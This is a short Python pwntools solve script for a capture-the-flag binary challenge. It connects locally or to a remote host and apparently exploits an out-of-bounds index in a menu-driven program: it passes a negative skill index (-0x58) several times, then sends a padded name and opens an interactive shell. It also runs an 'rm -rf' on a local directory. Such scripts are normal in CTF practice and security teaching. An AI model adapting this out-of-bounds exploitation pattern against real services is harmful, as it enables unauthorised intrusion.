from pwn import *
import sys
import os
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return exe.process()

os.system("rm -rf ./db_dir")
chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def atk(hidden, riel = False):
    sla(b'>> ', b'1')
    if riel:
        sla(b'use hiden methods?(1:yes/0:no):', str(hidden).encode())

def chghost():
    sla(b'>> ', b'2')

def chgskill(idx):
    sla(b'>> ', b'3')
    sla(b'>> ', str(idx).encode())

def main():
    sla(b'login:', b'1' * 9)
    chgskill(-0x58)
    atk(0, True)
    chgskill(-0x58)
    atk(0, True)
    chgskill(-0x58)
    atk(0, True)
    chgskill(-0x58)
    atk(0, True)
    sa(b'what\'s your name:', b'a' * 0x40)
    check()

if __name__ == "__main__":
    main()
